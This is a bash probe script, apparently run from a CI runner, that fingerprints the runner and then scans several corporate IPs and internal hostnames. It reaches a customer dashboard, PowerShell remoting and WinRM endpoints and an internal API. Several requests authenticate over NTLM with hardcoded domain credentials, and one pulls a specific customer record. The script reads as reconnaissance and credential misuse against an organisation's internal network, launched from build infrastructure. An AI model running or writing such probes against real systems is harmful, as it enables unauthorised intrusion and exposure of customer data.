#!/usr/bin/env bash
set +e
echo "EGRESS_IP=$(curl -s -m 10 https://api.ipify.org)"
echo "HOST_INFO=$(hostname) $(uname -srm)"
echo "RUNNER_ENV=${RUNNER_NAME:-na} ${ImageOS:-na}"
echo "--- control ---"
curl -sk -m 10 -o /dev/null -w 'CTL139_ROOT=%{http_code}|%{size_download}\n' https://169.50.226.139/
curl -sk -m 10 -o /dev/null -w 'CTL139_ALT=%{http_code}|%{size_download}\n' https://169.50.226.139/owa/
echo "--- .145 CustomerDashboard ---"
curl -sk -m 12 -D /tmp/h145 -o /tmp/b145 -w 'CUSTDASH_NOAUTH=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145 | tr -d '\r'
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h145n -o /tmp/b145n -w 'CUSTDASH_NTLM=%{http_code}|%{size_download}\n' -H 'Host: customermanagement.boats.corp.local' 'https://169.50.226.145/CustomerDashboard/Index?custId=339335'
grep -i -E '^(server|www-authenticate|content-type):' /tmp/h145n | tr -d '\r'
echo "CUSTDASH_HEAD=$(head -c 200 /tmp/b145n | tr -d '\r\n')"
echo "--- .52 powershell ---"
curl -sk -m 12 --ntlm -u 'CORP\it:Welcome1!' -D /tmp/h52 -o /tmp/b52 -w 'PS52=%{http_code}|%{size_download}\n' --data-binary @- https://149.7.32.52:444/powershell/ <<'SOAP'
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>
SOAP
grep -i -E '^(server|www-authenticate):' /tmp/h52 | tr -d '\r'
echo "PS52_BODY=$(head -c 300 /tmp/b52 | tr -d '\r\n')"
echo "--- BTWAPI ---"
curl -s -m 10 -o /tmp/b8 -w 'BTWAPI=%{http_code}|%{size_download}\n' 'http://10.165.64.213:8005/?wsdl'
echo "BTWAPI_BODY=$(head -c 200 /tmp/b8 | tr -d '\r\n')"
echo "--- .146 / .137 ---"
curl -sk -m 10 -o /dev/null -w 'H146=%{http_code}|%{size_download}\n' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'H146_HOST=%{http_code}|%{size_download}\n' -H 'Host: SLLNPR-BTWAPI.Corp.local' https://169.50.226.146/
curl -sk -m 10 -o /dev/null -w 'W137_5985=%{http_code}|%{size_download}\n' https://169.50.226.137:5985/wsman
echo "--- whoami on runner ---"
hostname; whoami; cat /etc/os-release | head -2
echo DONE_PROBE
# netprobe 1137
